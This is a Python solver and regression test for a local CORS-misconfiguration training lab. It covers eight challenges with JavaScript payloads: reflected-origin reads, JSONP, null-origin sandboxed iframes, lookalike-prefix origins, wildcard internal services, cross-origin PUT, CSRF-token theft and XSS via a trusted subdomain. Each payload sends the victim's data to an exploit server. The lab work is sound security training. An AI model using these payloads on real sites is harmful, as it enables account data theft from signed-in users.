#!/usr/bin/env python3
"""Solves every challenge of the CORS lab the intended way, over HTTP only.

    python3 labs/cors/tests/solve.py                # all eight
    python3 labs/cors/tests/solve.py null prefix    # only these

Every attack is a page on the exploit server that a signed-in customer opens. The page reads
something through the customer's browser and posts it back to the exploit server, where this
script finds it in the log. It is the lab's regression test and a compact walkthrough. Spoilers.
"""
import json
import os
import socket
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "cors"
APP = os.environ.get("CORS_APP_URL", "http://127.0.0.1:8140")
EXPLOIT = os.environ.get("CORS_EXPLOIT_URL", "http://localhost:8141")
STATUS = APP[:-1] + "2"
AGENT = "http://127.0.0.1:8149"
URLS = [APP, EXPLOIT, STATUS]


def need(condition, message):
    if not condition:
        raise AssertionError(message)


class Attacker:
    """Our own Pigeonpost account plus the exploit server."""

    def __init__(self):
        self.server = Client(EXPLOIT)
        self.json = {"Accept": "application/json"}
        self.web = Client(APP)
        self.name = "solver%d" % (time.time() * 1000 % 10 ** 9)
        self.web.post("/register", {"username": self.name, "password": "correct-horse", "display": "Solver"})
        need("Good to see you" in self.web.get("/").text, "sign-up failed")
        self.pages = 0

    def attack(self, victim, body):
        self.pages += 1
        path = "/p%d" % self.pages
        reply = self.server.post("/_/save", {"path": path, "body": body, "headers": "Content-Type: text/html; charset=utf-8"},
                                 headers=self.json).json()
        need(reply.get("ok"), "exploit server refused the page: %s" % reply)
        reply = self.server.post("/_/deliver", {"victim": victim, "path": path}, headers=self.json).json()
        need(reply.get("ok"), "could not send %s: %s" % (victim, reply))

    def loot(self, drop, seconds=45):
        """Body of the request that arrived at /x/<drop>."""
        deadline = time.monotonic() + seconds
        while time.monotonic() < deadline:
            for hit in self.server.get("/_/state.json").json()["hits"]:
                if hit["uri"] == "/x/" + drop:
                    return hit["body"]
            time.sleep(0.6)
        raise AssertionError("nothing arrived at %s/x/%s: the page could not read the answer" % (EXPLOIT, drop))


def script(code):
    return "<!doctype html><script>%s</script>" % code


def js_string(text):
    """A JavaScript string literal that is safe inside a script block: no literal </script>."""
    return json.dumps(text).replace("</", "<\\/")


def send(drop):
    """JavaScript: a function that posts its argument to the exploit server."""
    return "(t => fetch('%s/x/%s', {method: 'POST', body: t}))" % (EXPLOIT, drop)


def read(url, drop):
    """JavaScript: fetch `url` with the visitor's cookies and post the answer back."""
    return "fetch('%s', {credentials: 'include'}).then(r => r.text()).then%s" % (url, send(drop))


def headers_for(path, origin, client=None):
    reply = (client or Client(APP)).get(path, headers={"Origin": origin})
    return reply.headers.get("Access-Control-Allow-Origin"), reply.headers.get("Access-Control-Allow-Credentials")


def flag_in(text, what):
    found = FLAG_RE.search(text)
    need(found, "no flag in what came back for %s: %s" % (what, text[:160]))
    return found.group(0)


# 1 ---------------------------------------------------------------------------------------
def reflect(me):
    """Whatever Origin asks is allowed, with credentials: any site can read the account."""
    need(headers_for("/api/v1/account", "https://anything.example") == ("https://anything.example", "true"),
         "the account API should reflect any origin")
    me.attack("maya", script(read(APP + "/api/v1/account", "reflect")))
    return flag_in(me.loot("reflect"), "reflect")


# 2 ---------------------------------------------------------------------------------------
def jsonp(me):
    """No CORS headers at all. But the answer can be asked for as a script, and scripts load from anywhere."""
    need(headers_for("/api/v1/usage", "https://anything.example")[0] is None, "the usage API should send no CORS headers")
    need(me.web.get("/api/v1/usage", {"callback": "grab"}).text.startswith("grab({"), "the usage API should speak JSONP")
    page = ("<!doctype html><script>function grab(data) { %s(JSON.stringify(data)); }</script>"
            '<script src="%s/api/v1/usage?callback=grab"></script>' % (send("jsonp"), APP))
    me.attack("otto", page)
    return flag_in(me.loot("jsonp"), "jsonp")


# 3 ---------------------------------------------------------------------------------------
def null(me):
    """The allowlist contains "null". A sandboxed frame has exactly that origin."""
    need(headers_for("/api/v1/billing", "https://anything.example")[0] is None, "billing should refuse other sites")
    need(headers_for("/api/v1/billing", "null") == ("null", "true"), "billing should trust the null origin")
    inner = "<script>%s</script>" % read(APP + "/api/v1/billing", "null")
    me.attack("jules", '<!doctype html><iframe sandbox="allow-scripts" srcdoc="%s"></iframe>' % inner.replace('"', "&quot;"))
    return flag_in(me.loot("null"), "null")


# 4 ---------------------------------------------------------------------------------------
def prefix(me):
    """Allowed if the origin STARTS with the site's address. So does 127.0.0.1.localhost."""
    need(headers_for("/api/v2/domains", "http://localhost:8141")[0] is None, "v2 should refuse the exploit server's usual origin")
    lookalike = "http://127.0.0.1.localhost:%s" % EXPLOIT.rsplit(":", 1)[1]
    need(headers_for("/api/v2/domains", lookalike) == (lookalike, "true"), "v2 should trust an origin that starts like the site")
    code = ("if (location.hostname === 'localhost') { location = '%s' + location.pathname; } else { %s; }"
            % (lookalike, read(APP + "/api/v2/domains", "prefix")))
    me.attack("priya", script(code))
    return flag_in(me.loot("prefix"), "prefix")


# 5 ---------------------------------------------------------------------------------------
def internal(me):
    """Access-Control-Allow-Origin: * on a service only the operator can reach. His browser can."""
    me.attack("hugo", script("fetch('%s/').then(r => r.text()).then%s" % (AGENT, send("agent-index"))))
    index = json.loads(me.loot("agent-index"))
    need("/v1/config" in index.get("endpoints", []), "the agent should list its endpoints")
    me.attack("hugo", script("fetch('%s/v1/config').then(r => r.text()).then%s" % (AGENT, send("internal"))))
    return flag_in(me.loot("internal"), "internal")


# 6 ---------------------------------------------------------------------------------------
def team(me):
    """CORS that allows writing: the preflight says yes to PUT and JSON from anywhere."""
    preflight = Client(APP).request("OPTIONS", "/api/v1/team/members", headers={
        "Origin": EXPLOIT, "Access-Control-Request-Method": "PUT", "Access-Control-Request-Headers": "content-type"})
    need(preflight.status == 204 and "PUT" in preflight.headers.get("Access-Control-Allow-Methods", ""), "the preflight should allow PUT")
    need("FLAG{" not in me.web.get("/team").text, "we should not be in anybody else's team yet")
    code = ("fetch('%s/api/v1/team/members', {method: 'PUT', credentials: 'include', "
            "headers: {'Content-Type': 'application/json'}, body: JSON.stringify({member: '%s', role: 'member'})})"
            ".then(r => r.text()).then%s" % (APP, me.name, send("team")))
    me.attack("bea", script(code))
    need('"ok": true' in me.loot("team"), "the team API refused the request")
    return flag_in(me.web.get("/team").text, "team")


# 7 ---------------------------------------------------------------------------------------
def export(me):
    """The export has a proper CSRF token. With CORS open, the page that holds the token is readable."""
    need(headers_for("/settings", "https://anything.example", me.web) == ("https://anything.example", "true"),
         "the settings pages should be readable by other sites")
    code = ("fetch('%(app)s/settings', {credentials: 'include'}).then(r => r.text()).then(page => {"
            " const token = page.match(/name=\"csrf\" value=\"([0-9a-f]+)\"/)[1];"
            " return fetch('%(app)s/settings/export', {method: 'POST', credentials: 'include',"
            " headers: {'Content-Type': 'application/x-www-form-urlencoded'}, body: 'csrf=' + token});"
            "}).then(r => r.text()).then%(send)s" % {"app": APP, "send": send("export")})
    me.attack("ilse", script(code))
    return flag_in(me.loot("export"), "export")


# 8 ---------------------------------------------------------------------------------------
def status(me):
    """The admin API only trusts Pigeonpost's own services. One of them has an XSS, and a script
    running there is, for the API, one of the family."""
    need(headers_for("/api/v1/admin/master", EXPLOIT)[0] is None, "the admin API should refuse the exploit server")
    need(headers_for("/api/v1/admin/master", STATUS) == (STATUS, "true"), "the admin API should trust the status page")
    need(Client(APP[:-1] + "1").get("/").status == 421, "the exploit server must not answer on the site's own host")
    marker = "<u>zqx7</u>"
    need(marker in Client(STATUS).get("/", {"incident": marker}).text, "the status page should reflect the incident as typed")
    payload = "<script>%s</script>" % read(APP + "/api/v1/admin/master", "status")
    me.attack("wim", script("location = '%s/?incident=' + encodeURIComponent(%s)" % (STATUS, js_string(payload))))
    return flag_in(me.loot("status"), "status")


CHALLENGES = [
    ("reflect", reflect), ("jsonp", jsonp), ("null", null), ("prefix", prefix),
    ("internal", internal), ("team", team), ("export", export), ("status", status),
]


# What must NOT work.
def isolation(me):
    problems = []
    # Each customer answers only through their own endpoint: Wim's browser on the open account API
    # and Maya's on the admin API must come back with errors, not with keys.
    me.attack("wim", script(read(APP + "/api/v1/account", "iso-wim")))
    me.attack("maya", script("location = '%s/?incident=' + encodeURIComponent(%s)"
                             % (STATUS, js_string("<script>%s</script>" % read(APP + "/api/v1/admin/master", "iso-maya")))))
    for drop in ("iso-wim", "iso-maya"):
        if "FLAG{" in me.loot(drop):
            problems.append("%s: a customer leaked a key through somebody else's endpoint" % drop)
    if not os.environ.get("WEBSEC_HARNESS"):
        probe = socket.socket()
        probe.settimeout(2)
        try:
            probe.connect(("127.0.0.1", 8149))
            problems.append("the delivery agent is reachable from outside the lab")
        except OSError:
            pass
        finally:
            probe.close()
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    me = Attacker()
    me.server.post("/_/clear", headers=me.json)
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver(me)
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation(me)
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
